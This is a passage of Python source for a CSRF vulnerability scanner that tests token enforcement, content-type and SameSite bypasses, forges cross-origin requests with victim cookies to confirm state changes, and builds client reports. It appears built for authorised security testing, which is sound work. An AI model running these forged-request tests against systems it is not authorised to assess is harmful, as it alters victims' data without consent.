                return {"passed": None, "reason": "no_response", "severity": "INFO"}

            # Success response = token not required = BROKEN enforcement
            token_optional = r.status_code in (200, 201, 302, 204)
            sem = SemanticStateHasher.response_semantic_meaning(r, baseline.body)

            # Refine: if success keyword present in response → definitely broken
            definitely_broken = token_optional and sem.get("success", False)

            return {
                "passed": not token_optional,
                "status_code": r.status_code,
                "severity": "CRITICAL" if definitely_broken else ("HIGH" if token_optional else "PASS"),
                "evidence": (f"Endpoint accepted request without token (HTTP {r.status_code})"
                             if token_optional else "Correctly rejected missing token"),
                "semantic_success": sem.get("success"),
                "finding_type": FindingType.TOKEN_OMISSION_BYPASS.value if token_optional else None,
            }
        except Exception as exc:
            return {"passed": None, "reason": str(exc)[:80], "severity": "INFO"}

    # ── Sub-test 3: Mutation Tolerance ────────────────────────────────────

    def _test_mutation(self, ep: "Endpoint", token_field: str,
                       token_val: Optional[str],
                       baseline: "CSRFBaseline") -> Dict:
        """Can we mutate the token and still bypass validation?"""
        if not token_val or not isinstance(token_val, str) or len(token_val) < 4 or not self._client._budget.acquire_token():
            return {"passed": None, "reason": "no_token_or_budget_or_short", "severity": "INFO"}

        mutations = {
            "append_x":    token_val + "X",
            "remove_last": token_val[:-1] if len(token_val) > 4 else token_val + "Y",
            "uppercase":   token_val.upper(),
            "lowercase":   token_val.lower(),
        }

        successful_mutations = []
        try:
            for mut_name, mutated in mutations.items():
                payload = {p: "test_mutation" for p in (ep.params or ["data"])[:4]}
                payload[token_field] = mutated
                r = self._client.post(ep.url, data=payload,
                                      headers={"Origin": self._cfg.attacker_origin},
                                      pool="token")
                if r and r.status_code not in (400, 401, 403, 422):
                    successful_mutations.append({"mutation": mut_name, "status": r.status_code})

            passed = len(successful_mutations) == 0
            return {
                "passed": passed,
                "severity": "HIGH" if not passed else "PASS",
                "successful_mutations": successful_mutations,
                "evidence": (f"Mutations accepted: {[m['mutation'] for m in successful_mutations]}"
                             if not passed else "All mutations rejected"),
                "finding_type": FindingType.TOKEN_MUTATION_BYPASS.value if not passed else None,
            }
        except Exception as exc:
            return {"passed": None, "reason": str(exc)[:80], "severity": "INFO"}

    # ── Sub-test 4: Cross-User Reuse ──────────────────────────────────────

    def _test_cross_user_reuse(self, ep: "Endpoint", token_field: str,
                               token_val: Optional[str]) -> Dict:
        """Can user A's token be submitted by a completely different (anon) user?"""
        if not token_val:
            return {"passed": None, "reason": "no_token_to_test", "severity": "INFO"}
        try:
            # Use fresh session with NO victim cookies — simulates different user
            anon = requests.Session()
            anon.verify = self._cfg.verify_ssl

            payload = {p: "test_reuse" for p in (ep.params or ["data"])[:4]}
            payload[token_field] = token_val

            r = anon.post(ep.url, data=payload,
                          headers={"Origin": self._cfg.attacker_origin},
                          timeout=self._cfg.timeout, allow_redirects=False)

            reusable = r.status_code not in (400, 401, 403, 422)
            return {
                "passed": not reusable,
                "status_code": r.status_code,
                "severity": "HIGH" if reusable else "PASS",
                "evidence": ("Token accepted by anonymous session — not user-bound"
                             if reusable else "Anonymous session correctly rejected"),
                "finding_type": FindingType.TOKEN_CROSS_USER_REUSE.value if reusable else None,
            }
        except Exception as exc:
            return {"passed": None, "reason": str(exc)[:80], "severity": "INFO"}

    # ── Sub-test 5: Expiration ────────────────────────────────────────────

    def _test_expiration(self, ep: "Endpoint", token_field: str,
                         token_val: Optional[str]) -> Dict:
        """Do tokens change between requests? Static tokens are weaker."""
        if not token_val or not self._client._budget.acquire_token():
            return {"passed": None, "reason": "no_token_or_budget", "severity": "INFO"}
        try:
            r = self._client.get(ep.url, pool="token")
            if r is None:
                return {"passed": None, "reason": "no_response", "severity": "INFO"}
            ti = _extract_tokens(r)
            new_token = ti.value if ti.present else None

            rotated = (new_token is not None and new_token != token_val)
            return {
                "passed": rotated,
                "severity": "LOW" if not rotated else "PASS",
                "evidence": ("Token rotated per-request (strong)" if rotated
                             else "Token appears static — no per-request rotation"),
            }
        except Exception as exc:
            return {"passed": None, "reason": str(exc)[:80], "severity": "INFO"}

    # ── Sub-test 6: Entropy ───────────────────────────────────────────────

    def _test_entropy(self, token_val: Optional[str]) -> Dict:
        """Is the token cryptographically random?"""
        if not token_val:
            return {"passed": None, "reason": "no_token", "severity": "INFO"}
        analysis = TokenEntropyAnalyzer.analyze(token_val)
        strong = analysis["quality"] in ("STRONG", "MODERATE")
        return {
            "passed": strong,
            "entropy": analysis["entropy"],
            "quality": analysis["quality"],
            "length":  analysis["length"],
            "issues":  analysis["issues"],
            "severity": "MEDIUM" if not strong else "PASS",
            "evidence": f"Token quality: {analysis['quality']} (entropy={analysis['entropy']:.2f})",
        }


# ═══════════════════════════════════════════════════════════════════════════════
# §v3-D  CONTENT-TYPE BYPASS DETECTOR (v3.0)
# Tests whether CSRF validation differs across content types.
# JSON endpoints often skip CSRF checks that form-encoded endpoints enforce.
# ═══════════════════════════════════════════════════════════════════════════════

class ContentTypeBypassDetector:
    """
    v3.0: Tests whether switching content type bypasses CSRF validation.

    Real vulnerability: App validates CSRF on application/x-www-form-urlencoded
    but not on application/json — attacker sends JSON and bypasses the check.
    """

    _CONTENT_TYPES = [
        ("application/json",                  "json"),
        ("application/x-www-form-urlencoded", "form"),
        ("text/plain",                        "text_plain"),
        ("application/xml",                   "xml"),
        ("multipart/form-data",               "multipart"),
    ]

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def test(self, ep: "Endpoint", baseline: "CSRFBaseline") -> Optional[Dict]:
        """
        Returns a finding dict if content-type bypass is detected, else None.
        We test each content type WITHOUT a CSRF token and check if server accepts.
        """
        results: Dict[str, int] = {}

        for ct, label in self._CONTENT_TYPES:
            if not self._client._budget.acquire_token():
                break
            try:
                payload = {p: "ct_bypass_test" for p in (ep.params or ["data"])[:4]}

                if label == "json":
                    r = self._client.request(
                        ep.method, ep.url,
                        headers={"Content-Type": ct, "Origin": self._cfg.attacker_origin},
                        json_body=payload, pool="token")
                else:
                    r = self._client.request(
                        ep.method, ep.url,
                        headers={"Content-Type": ct, "Origin": self._cfg.attacker_origin},
                        data=payload, pool="token")

                if r:
                    results[label] = r.status_code
            except Exception:
                pass

        if not results:
            return None

        # Find content types that bypass (accepted without token)
        bypassed = {ct: code for ct, code in results.items()
                    if code in (200, 201, 302, 204)}

        # Find content types that are properly rejected
        protected = {ct: code for ct, code in results.items()
                     if code in (400, 401, 403, 422)}

        if bypassed and protected:
            # Partial protection = bypass exists
            return {
                "bypassed_types": bypassed,
                "protected_types": protected,
                "finding_type": FindingType.CONTENT_TYPE_JSON_BYPASS.value,
                "severity": "HIGH",
                "description": (
                    f"CSRF validation enforced for {list(protected.keys())} "
                    f"but bypassed via {list(bypassed.keys())}. "
                    f"Attacker can switch content type to skip CSRF check."
                ),
            }
        return None


# ═══════════════════════════════════════════════════════════════════════════════
# §v3-E  SAMESITE BYPASS ANALYZER (v3.0)
# Tests SameSite=Lax bypass via top-level navigation GET attacks.
# Goes beyond v2.0's passive SameSite detection to active bypass testing.
# ═══════════════════════════════════════════════════════════════════════════════

class SameSiteBypassAnalyzer:
    """
    v3.0: Active SameSite=Lax bypass detection.

    SameSite=Lax allows cookies to be sent on TOP-LEVEL NAVIGATION (user clicking
    a link that navigates to target.com). If a state-modifying endpoint also accepts
    GET requests, an attacker can bypass SameSite=Lax via a link click.

    Two-part test:
      1. Does session cookie use SameSite=Lax (or is missing)?
      2. Does endpoint accept GET for state modification?
      Both True → top-level navigation CSRF is possible.
    """

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def test(self, ep: "Endpoint", baseline: "CSRFBaseline") -> Optional[Dict]:
        """Returns finding if SameSite=Lax + GET-state-change bypass exists."""
        if not self._cfg.samesite_lax_test:
            return None

        # Check SameSite policy on all session cookies
        lax_cookies = []
        missing_cookies = []
        for c in baseline.cookie_analysis:
            ss = (c.samesite or "").lower()
            if ss == "lax":
                lax_cookies.append(c.name)
            elif ss in ("", "missing", "none"):
                missing_cookies.append(c.name)

        # Only test if SameSite is Lax or missing (Strict is safe)
        vulnerable_cookies = lax_cookies + missing_cookies
        if not vulnerable_cookies:
            return None

        # Check: does endpoint accept GET for state modification?
        if ep.method.upper() == "GET":
            # Already a GET endpoint — check if it modifies state
            if classify_path_heuristics(ep.url, ep.method)["is_state_change"]:
                return self._build_finding(ep, vulnerable_cookies, lax_cookies,
                                           "endpoint_is_get_state_change")
        else:
            # POST endpoint — does it also accept GET? (method override)
            if not self._client._budget.acquire_token():
                return None
            try:
                r = self._client.get(
                    ep.url,
                    params={p: "samesite_test" for p in (ep.params or ["a"])[:2]},
                    pool="token")
                if r and r.status_code not in (405, 400, 404):
                    # Endpoint accepted GET — could be exploited via top-level nav
                    return self._build_finding(ep, vulnerable_cookies, lax_cookies,
                                               "get_method_accepted_on_post_endpoint")
            except Exception:
                pass
        return None

    def _build_finding(self, ep: "Endpoint", vulnerable_cookies: List[str],
                       lax_cookies: List[str], vector: str) -> Dict:
        policy = "SameSite=Lax" if lax_cookies else "SameSite=missing"
        return {
            "finding_type": FindingType.SAMESITE_LAX_BYPASS.value,
            "severity":     "MEDIUM",
            "vector":       vector,
            "cookies":      vulnerable_cookies,
            "samesite_policy": policy,
            "description": (
                f"SameSite bypass via top-level navigation: "
                f"Cookie policy is {policy} and endpoint accepts GET. "
                f"Attacker can trick victim into clicking a link that navigates to "
                f"{ep.url} with forged parameters—browser sends cookies automatically."
            ),
            "attack_chain": [
                "1. Attacker crafts URL: " + ep.url + "?action=harmful_value",
                "2. Victim clicks link (top-level navigation)",
                f"3. Browser sends {policy} cookies automatically",
                "4. Server processes request as authenticated action",
            ],
        }


# ═══════════════════════════════════════════════════════════════════════════════
# §v3-F  FORENSIC VERDICT ENGINE (v3.0)
# Burden-of-proof inversion: assume VULNERABLE until proven SAFE.
# Synthesises token depth, cross-origin test, and idempotency into final verdict.
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class ForensicVerdict:
    endpoint_url:         str
    verdict:              str          # VULNERABLE | PROBABLE | LOW_RISK | SAFE
    confidence:           float        # 0.0–1.0
    vulnerability_score:  float        # starts at 1.0, reduced by passing tests
    token_strength:       float        # from TokenValidationDepthTester
    cross_origin_confidence: float     # from ThreeSessionOrchestrator
    evidence_tier:        str
    factors:              List[str]
    primary_finding_type: Optional[str]


class ForensicVerdictEngine:
    """
    v3.0: Synthesises all validation results into a forensic verdict.

    Starts with vulnerability_score = 1.0 (assume vulnerable).
    Each passed test REDUCES the score. Only endpoints that pass all critical
    tests achieve SAFE verdict. This inverts the burden of proof.

    Gate 1 (Token Validation): 40% of vulnerability score
    Gate 2 (Cross-Origin State): 35% of vulnerability score
    Gate 3 (Idempotency):        25% of vulnerability score
    """

    def synthesise(
        self,
        ep: "Endpoint",
        baseline: "CSRFBaseline",
        token_depth: Optional[TokenDepthResult],
        cross_origin: Optional["ThreeSessionOrchestrator.CrossOriginResult"],
        idempotent: bool = False,
    ) -> ForensicVerdict:

        vuln_score = 1.0  # Start at fully vulnerable
        factors    = []
        primary_ft = None

        # ── Gate 1: Token Validation ────────────────────────────────────────
        token_strength = 0.0
        if token_depth:
            token_strength = token_depth.strength_score
            reduction = token_strength * 0.40
            vuln_score -= reduction
            if token_depth.overall_verdict == "BROKEN":
                factors.append(f"Token validation BROKEN (score={token_strength:.2f})")
                primary_ft = (token_depth.critical_failures[0]
                              if token_depth.critical_failures else FindingType.WEAK_TOKEN_VALIDATION.value)
            elif token_depth.overall_verdict == "STRONG":
                factors.append(f"Token validation STRONG (score={token_strength:.2f})")
            else:
                factors.append(f"Token validation {token_depth.overall_verdict} (score={token_strength:.2f})")
        else:
            # No token detected = worst case
            factors.append("No CSRF token detected on state-changing endpoint")
            primary_ft = FindingType.MISSING_CSRF_TOKEN.value

        # ── Gate 2: Cross-Origin State Modification ──────────────────────────
        cors_confidence = 0.0
        evidence_tier   = "T3_WEAK"
        if cross_origin:
            cors_confidence = cross_origin.confidence
            evidence_tier   = cross_origin.evidence_tier
            if cross_origin.state_changed and cross_origin.request_was_processed:
                # Attacker confirmed modified state — strongest evidence
                vuln_score -= 0.0  # No reduction — this CONFIRMS vulnerability
                factors.append(f"Cross-origin state modification CONFIRMED by observer "
                               f"({evidence_tier}, confidence={cors_confidence:.0%})")
                primary_ft = primary_ft or FindingType.CROSS_ORIGIN_STATE_CHANGE.value
            elif cross_origin.is_cached_fp:
                # Result unreliable due to caching
                vuln_score -= 0.10  # Minimal reduction
                factors.append(f"Cross-origin test UNRELIABLE (cached response detected)")
            else:
                # Attacker was blocked — reduce vulnerability score
                reduction = (1.0 - cors_confidence) * 0.35
                vuln_score -= reduction
                factors.append(f"Cross-origin request {'processed' if cross_origin.request_was_processed else 'blocked'} "
                               f"(status={cross_origin.attacker_status})")
        else:
            factors.append("Cross-origin test not executed (no victim session)")

        # ── Gate 3: Idempotency ──────────────────────────────────────────────
        if idempotent:
            vuln_score -= 0.25
            factors.append("Endpoint is idempotent (identical requests = identical responses)")
        else:
            factors.append("Endpoint is NOT idempotent (modifies state)")

        # ── Clamp and determine verdict ──────────────────────────────────────
        vuln_score = max(0.0, min(1.0, vuln_score))
        confidence = vuln_score

        if vuln_score >= 0.60:
            verdict = "VULNERABLE"
        elif vuln_score >= 0.35:
            verdict = "PROBABLE"
        elif vuln_score >= 0.15:
            verdict = "LOW_RISK"
        else:
            verdict = "SAFE"

        # Override: confirmed cross-origin state change = always VULNERABLE
        if (cross_origin and cross_origin.state_changed and
                cross_origin.request_was_processed and not cross_origin.is_cached_fp):
            verdict = "VULNERABLE"
            confidence = 0.95

        return ForensicVerdict(
            endpoint_url=ep.url,
            verdict=verdict,
            confidence=round(confidence, 3),
            vulnerability_score=round(vuln_score, 3),
            token_strength=token_strength,
            cross_origin_confidence=cors_confidence,
            evidence_tier=evidence_tier,
            factors=factors,
            primary_finding_type=primary_ft,
        )


# ═══════════════════════════════════════════════════════════════════════════════
# §18c  ENHANCEMENT — DUAL ROLE ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

class DualRoleEngine:
    """
    Coordinates the victim → attacker role transition for realistic CSRF simulation.

    PHASE A (VICTIM)   — Capture authenticated resource state before any attack.
    PHASE B (ATTACKER) — Forge the same state-changing request cross-origin.
    PHASE C (CONFIRM)  — Re-capture state as victim and compare before/after.

    This produces irrefutable, timestamped evidence:
      "We observed state S₀, forged action A, observed state S₁ ≠ S₀ — exploit confirmed."
    Not a theoretical possibility — a proven, reproducible exploit chain.
    """

    @dataclass
    class ExploitChain:
        endpoint_url:        str
        http_method:         str
        technique:           str
        session_id:          str         # hash of victim cookies (no raw values)
        csrf_token_present:  bool
        csrf_token_value:    Optional[str]  # masked in reports
        timeline:            List[Dict]
        before_state:        Dict[str, Any]
        forge_result:        Dict[str, Any]
        after_state:         Dict[str, Any]
        state_change_delta:  float
        hash_changed:        bool
        exploited:           bool = False

        @property
        def token_display(self) -> str:
            if not self.csrf_token_value:
                return "absent"
            v = self.csrf_token_value
            return f"{v[:4]}...{v[-4:]}" if len(v) > 8 else "***"

        def to_dict(self) -> Dict:
            return {
                "endpoint_url":       self.endpoint_url,
                "http_method":        self.http_method,
                "technique":          self.technique,
                "session_id":         self.session_id,
                "csrf_token_present": self.csrf_token_present,
                "csrf_token_display": self.token_display,
                "exploited":          self.exploited,
                "state_change_delta": round(self.state_change_delta, 4),
                "hash_changed":       self.hash_changed,
                "timeline":           self.timeline,
                "before_state":       {k: v for k, v in self.before_state.items()
                                       if k != "snippet"},
                "forge_result":       self.forge_result,
                "after_state":        {k: v for k, v in self.after_state.items()
                                       if k != "snippet"},
            }

    def __init__(self, victim_mgr: VictimSessionManager,
                 cfg: "ScanConfig"):
        self._victim  = victim_mgr
        self._cfg     = cfg
        self._chains: List[DualRoleEngine.ExploitChain] = []
        self._lock    = threading.Lock()

    @staticmethod
    def _event(timeline: List[Dict], role: str, action: str,
               url: str, status: int, detail: str = "") -> None:
        timeline.append({
            "ts":     now_iso(),
            "role":   role,
            "action": action,
            "url":    url[:80],
            "status": status,
            "detail": detail[:250],
        })

    def simulate(self, ep: "Endpoint", baseline: "CSRFBaseline",
                 technique: str) -> Optional["DualRoleEngine.ExploitChain"]:
        """
        Full dual-role simulation for one endpoint.
        Returns a confirmed ExploitChain or None if the server is protected.
        """
        if not self._victim.is_established:
            return None

        v_cookies  = self._victim.victim_cookies
        session_id = hashlib.md5(
            ";".join(f"{k}={v}" for k, v in sorted(v_cookies.items())).encode()
        ).hexdigest()[:16]

        timeline: List[Dict] = []

        # ── Phase A: Victim baseline ───────────────────────────────────────
        self._event(timeline, "VICTIM", "capture_before", ep.url, 0,
                    "Recording resource state before forge")
        before = self._victim.capture_state(ep)
        self._event(timeline, "VICTIM", "baseline_captured", ep.url,
                    before.get("status", 0),
                    f"hash={before.get('body_hash','?')[:12]}  "
                    f"len={before.get('body_len', 0)}  "
                    f"token={before.get('has_token', False)}")

        # ── Phase B: Attacker forges ───────────────────────────────────────
        data = dict(ep.default_data or {p: "csrf_forge_test" for p in ep.params})
        self._event(timeline, "ATTACKER", "forge_start", ep.url, 0,
                    f"technique={technique}  origin={self._cfg.attacker_origin}")

        forged = self._victim.forge(ep, data, technique)
        if forged is None:
            self._event(timeline, "ATTACKER", "forge_failed", ep.url, 0,
                        "No response from target")
            return None

        self._event(timeline, "ATTACKER", "forge_response", ep.url,
                    forged.status_code,
                    f"HTTP {forged.status_code}  "
                    f"body_len={len(forged.text or '')}  "
                    f"location={forged.headers.get('Location','')[:60]}")

        # Server correctly rejected → not vulnerable
        if forged.status_code == 403:
            self._event(timeline, "SYSTEM", "protected", ep.url, 403,
                        "Server returned 403 — CSRF protection is enforced")
            return None

        # ── Phase C: Confirm state change ──────────────────────────────────
        self._event(timeline, "VICTIM", "capture_after", ep.url, 0,
                    "Re-fetching resource as victim to check state")
        after = self._victim.capture_state(ep)
        self._event(timeline, "VICTIM", "after_captured", ep.url,
                    after.get("status", 0),
                    f"hash={after.get('body_hash','?')[:12]}  len={after.get('body_len', 0)}")

        # Compute state delta
        bsnip   = before.get("snippet", "")
        asnip   = after.get("snippet",  "")
        delta   = sim_delta(bsnip, asnip) if bsnip or asnip else 0.0
        hchg    = (before.get("body_hash") != after.get("body_hash")
                   and bool(before.get("body_hash")) and bool(after.get("body_hash")))
        exploited = hchg or delta > (baseline.diff_threshold * 1.5)

        chain = DualRoleEngine.ExploitChain(
            endpoint_url        = ep.url,
            http_method         = ep.method,
            technique           = technique,
            session_id          = session_id,
            csrf_token_present  = bool(self._victim.victim_token),
            csrf_token_value    = self._victim.victim_token,
            timeline            = timeline,
            before_state        = before,
            forge_result        = {
                "status_code":    forged.status_code,
                "response_len":   len(forged.text or ""),
                "redirect_to":    forged.headers.get("Location", ""),
                "body_snippet":   (forged.text or "")[:300],
            },
            after_state         = after,
            state_change_delta  = delta,
            hash_changed        = hchg,
            exploited           = exploited,
        )

        verdict = "EXPLOIT CONFIRMED" if exploited else "no state change observed"
        self._event(timeline, "SYSTEM", "verdict", ep.url,
                    forged.status_code,
                    f"{verdict}  delta={delta:.1%}  hash_changed={hchg}")

        if exploited:
            found(f"[DualRole] {verdict} — {ep.method} {ep.url[:55]}  "
                  f"Δ={delta:.1%}  hash_changed={hchg}")

        with self._lock:
            self._chains.append(chain)

        return chain if exploited else None

    def all_chains(self) -> List["DualRoleEngine.ExploitChain"]:
        with self._lock:
            return list(self._chains)

    def confirmed_chains(self) -> List["DualRoleEngine.ExploitChain"]:
        with self._lock:
            return [c for c in self._chains if c.exploited]


# ═══════════════════════════════════════════════════════════════════════════════
# §18d  ENHANCEMENT — ADAPTIVE TOKEN/SAMESITE ENFORCEMENT VALIDATOR
# ═══════════════════════════════════════════════════════════════════════════════

class TokenEnforcementValidator:
    """
    Systematically proves whether the server actually validates CSRF tokens
    and SameSite policies — not just that the fields are present.

    For each state-changing endpoint:
      1. Submit a correct request (victim mode) → record response as "accepted baseline"
      2. Submit with invalid/empty/random token → if server accepts: token is decorative
      3. Submit with mismatched Origin/null → if server accepts: Origin check absent
      4. Check SameSite on session cookies: None/missing = browser-level protection absent

    Each check produces a ServerEnforcementResult with concrete before/after evidence.
    """

    @dataclass
    class ServerEnforcementResult:
        endpoint_url:       str
        token_field:        Optional[str]
        token_enforced:     bool            # False = token is decorative
        samesite_enforced:  bool            # False = browser protection absent
        origin_enforced:    bool            # False = Origin header not validated
        evidence:           Dict[str, Any]
        recommendations:    List[str]

    def __init__(self, client: HTTPClient, cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def validate(self, ep: "Endpoint",
                 baseline: "CSRFBaseline") -> "TokenEnforcementValidator.ServerEnforcementResult":
        token_field    = baseline.token_analysis.field_name if baseline.token_analysis else None
        token_enforced = True   # assume protected unless proven otherwise
        origin_enforced= True
        evidence: Dict[str, Any] = {}
        recs: List[str] = []

        if self._cfg.passive_validation_mode:
            has_token = baseline.token_analysis and baseline.token_analysis.present
            if not has_token:
                token_enforced = False
                evidence["token_enforced_heuristic"] = {
                    "verdict": "CSRF token is missing entirely from baseline parameters. Validation server-side is highly unlikely to be enforced.",
                }
                recs.append("Implement and validate anti-CSRF tokens server-side on all state-changing endpoints.")
            else:
                token_enforced = False
                evidence["token_enforced_heuristic"] = {
                    "verdict": "CSRF token field is present but active validation bypasses could not be confirmed passively.",
                }
                recs.append("Verify CSRF token validation depth using active session replay scanning.")

            origin_enforced = False
            evidence["origin_enforced_heuristic"] = {
                "verdict": "Origin header validation status could not be actively verified passively.",
            }
            recs.append("Ensure strict Origin/Referer header verification exists server-side.")

            samesite_enforced = False
            worst_policy = "missing"
            for c in baseline.cookie_analysis:
                ss = (c.samesite or "").lower()
                if ss == "strict":
                    samesite_enforced = True
                    worst_policy = "Strict"
                    break
                elif ss == "lax":
                    worst_policy = "Lax"
            if not samesite_enforced:
                recs.append(
                    f"Set SameSite=Strict (or at minimum Lax) on session cookies — "
                    f"current policy: {worst_policy}")

            evidence["samesite_policy"] = worst_policy

            return TokenEnforcementValidator.ServerEnforcementResult(
                endpoint_url=ep.url,
                token_field=token_field,
                token_enforced=token_enforced,
                samesite_enforced=samesite_enforced,
                origin_enforced=origin_enforced,
                evidence=evidence,
                recommendations=recs
            )

        # ── Check 1: Does server reject empty token? ──────────────────────
        if token_field and baseline.token_analysis and baseline.token_analysis.present:
            data = dict(ep.default_data or {p: "val" for p in ep.params})
            data[token_field] = ""   # submit empty token
            resp = self._client.post(ep.url, data=data,
                                     headers={"Origin": self._cfg.attacker_origin},
                                     pool="token")
            if resp and resp.status_code in (200, 201, 302):
                diff = sim_delta(baseline.body, resp.text or "")
                if diff < baseline.diff_threshold * 2:
                    token_enforced = False
                    evidence["empty_token_accepted"] = {
                        "status": resp.status_code,
                        "diff": round(diff, 4),
                        "verdict": "server accepted empty CSRF token — validation absent",
                    }
                    recs.append("Validate CSRF token server-side on every state-changing request")

        # ── Check 2: Does server reject random token? ─────────────────────
        if token_field and token_enforced:   # only if empty didn't already prove it
            data = dict(ep.default_data or {p: "val" for p in ep.params})
            data[token_field] = _random_token(32)
            resp = self._client.post(ep.url, data=data,
                                     headers={"Origin": self._cfg.attacker_origin},
                                     pool="token")
            if resp and resp.status_code in (200, 201, 302):
                diff = sim_delta(baseline.body, resp.text or "")
                if diff < baseline.diff_threshold * 2:
                    token_enforced = False
                    evidence["random_token_accepted"] = {
                        "status": resp.status_code,
                        "diff": round(diff, 4),
                        "verdict": "server accepted random CSRF token — validation absent",
                    }
                    recs.append("Reject requests with CSRF tokens not matching the session-bound value")

        # ── Check 3: Does server reject null Origin? ──────────────────────
        data = dict(ep.default_data or {p: "val" for p in ep.params})
        resp = self._client.post(ep.url, data=data,
                                  headers={"Origin": "null"}, pool="token")
        if resp and resp.status_code in (200, 201, 302):
            diff = sim_delta(baseline.body, resp.text or "")
            if diff < baseline.diff_threshold * 2:
                origin_enforced = False
                evidence["null_origin_accepted"] = {
                    "status": resp.status_code,
                    "verdict": "server accepted Origin: null (sandboxed iframe vector)",
                }
                recs.append("Reject requests with Origin: null — exploitable via sandboxed iframes")

        # ── Check 4: SameSite cookie policy ──────────────────────────────
        samesite_enforced = False
        worst_policy = "missing"
        for c in baseline.cookie_analysis:
            ss = (c.samesite or "").lower()
            if ss == "strict":
                samesite_enforced = True
                worst_policy = "Strict"
                break
            elif ss == "lax":
                worst_policy = "Lax"
        if not samesite_enforced:
            recs.append(
                f"Set SameSite=Strict (or at minimum Lax) on session cookies — "
                f"current policy: {worst_policy}")

        evidence["samesite_policy"] = worst_policy
        evidence["token_field"]     = token_field
        evidence["cookies_checked"] = [c.name for c in baseline.cookie_analysis]

        if not recs:
            recs.append("CSRF protection appears correctly implemented on this endpoint")

        return TokenEnforcementValidator.ServerEnforcementResult(
            endpoint_url      = ep.url,
            token_field       = token_field,
            token_enforced    = token_enforced,
            samesite_enforced = samesite_enforced,
            origin_enforced   = origin_enforced,
            evidence          = evidence,
            recommendations   = recs,
        )


# ═══════════════════════════════════════════════════════════════════════════════
# §18e  ENHANCEMENT — ADAPTIVE SCAN CONTROLLER (dynamic endpoint re-prioritisation)
# ═══════════════════════════════════════════════════════════════════════════════

class AdaptiveScanController:
    """
    Dynamically re-prioritises the endpoint scan queue based on real-time findings.

    Rules:
    - If a technique fires on endpoint A, promote that technique on related endpoints.
    - If an endpoint yields a CONFIRMED finding, promote all endpoints in the same
      workflow group to HIGH priority.
    - If an endpoint yields only FP hits, deprioritise it.
    - If budget < 20%, skip all but CRITICAL/HIGH-risk endpoints.

    This ensures the scanner behaves like a skilled attacker: pivot on confirmed
    wins, don't waste budget on dead ends.
    """

    def __init__(self, budget: AdaptiveBudgetManager,
                 memory: CSRFLearningMemory):
        self._budget  = budget
        self._memory  = memory
        self._lock    = threading.Lock()
        self._confirmed_workflows: Set[str] = set()
        self._fp_endpoints:        Set[str] = set()
        self._hot_techniques:      List[str] = []

    def on_confirmed(self, finding: "HandoffFinding") -> None:
        """React to a confirmed finding: escalate related endpoints."""
        with self._lock:
            self._memory.mark_success(finding.endpoint_url, finding.technique)
            self._hot_techniques.append(finding.technique)
            wf = finding.workflow_context.get("workflow_id")
            if wf:
                self._confirmed_workflows.add(wf)
        self._budget.signal_active(True)

    def on_fp(self, ep: "Endpoint") -> None:
        with self._lock:
            self._fp_endpoints.add(ep.key)

    def should_skip(self, ep: "Endpoint") -> bool:
        """Return True if this endpoint should be skipped given current scan state."""
        with self._lock:
            # Only skip if repeated FP AND very low risk AND not auth-related
            if (ep.key in self._fp_endpoints and ep.csrf_risk < 20
                    and not ep.is_auth_ep and not ep.is_login_ep):
                return True
        remaining_pct = 1.0 - (
            self._budget.total_used() / max(1, self._budget.total))
        # Budget crisis: skip only the absolute lowest-value endpoints
        if remaining_pct < 0.15 and ep.csrf_risk < 10 and not ep.is_auth_ep:
            return True
        return False

    def prioritise(self, eps: List["Endpoint"]) -> List["Endpoint"]:
        """Re-rank endpoint list based on current findings intelligence."""
        with self._lock:
            hot = set(self._hot_techniques)
            conf_wf = set(self._confirmed_workflows)
            fp_eps  = set(self._fp_endpoints)

        def _score(ep: "Endpoint") -> float:
            s = float(ep.csrf_risk)
            if ep.is_login_ep:                s += 30
            if ep.is_auth_ep:                 s += 20
            if ep.workflow_id in conf_wf:     s += 25   # related workflow confirmed
            if ep.key in fp_eps:              s -= 20   # depress FP endpoints
            return s

        return sorted(eps, key=_score, reverse=True)


# ═══════════════════════════════════════════════════════════════════════════════
# §18f  ENHANCEMENT — EVIDENCE CHAIN + CLIENT REPORT BUILDER
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class EvidenceChain:
    """
    Complete, provable evidence record for one confirmed CSRF vulnerability.
    Designed for direct use in client reports — no interpretation required.
    """
    finding_id:        str
    endpoint_url:      str
    http_method:       str
    severity:          str
    verification_grade:str
    timeline:          List[Dict]
    victim_before:     Dict[str, Any]    # state before attack
    attacker_request:  Dict[str, Any]    # exact forged request
    victim_after:      Dict[str, Any]    # state after attack
    state_changed:     bool
    delta:             float
    token_enforced:    bool
    samesite_enforced: bool
    origin_enforced:   bool
    remediation:       str
    curl_poc:          str


class ClientReportBuilder:
    """
    Builds a professional, evidence-driven client report in JSON and Markdown.

    Structure:
    1. Executive Summary  — risk score, key findings, business impact
    2. Methodology        — phases, scope, credentials used (masked)
    3. Findings           — per-endpoint, fully evidenced, with timeline
    4. Dual-Role Evidence — victim/attacker session logs (when available)
    5. Token Enforcement  — server-side validation results per endpoint
    6. Remediation Guide  — prioritised, framework-specific
    7. Retest Checklist   — exact steps to verify fixes
    """

    def __init__(self, cfg: "ScanConfig"):
        self._cfg = cfg

    def build(
        self,
        findings:       List["HandoffFinding"],
        correlations:   List[Dict],
        chains:         List[DualRoleEngine.ExploitChain],
        enforcement:    List[TokenEnforcementValidator.ServerEnforcementResult],
        cp_summary:     Dict,
        scan_meta:      Dict,
    ) -> str:
        """Write JSON + Markdown report. Returns path to the JSON file."""
        confirmed = [f for f in findings if f.verification_grade == VerificationGrade.CONFIRMED.value]
        probable  = [f for f in findings if f.verification_grade == VerificationGrade.PROBABLE.value]

        risk_score = self._risk_score(confirmed, correlations, chains)

        doc = {
            "report_type":      "CSRF Security Assessment",
            "generated_at":     now_iso(),
            "scan_metadata":    scan_meta,
            "executive_summary": {
                "risk_score":         risk_score,
                "risk_level":         ("CRITICAL" if risk_score >= 80 else
                                       "HIGH"     if risk_score >= 60 else
                                       "MEDIUM"   if risk_score >= 40 else "LOW"),
                "confirmed_vulns":    len(confirmed),
                "probable_vulns":     len(probable),
                "exploit_chains":     len([c for c in chains if c.exploited]),
                "endpoints_at_risk":  len({f.endpoint_url for f in confirmed}),
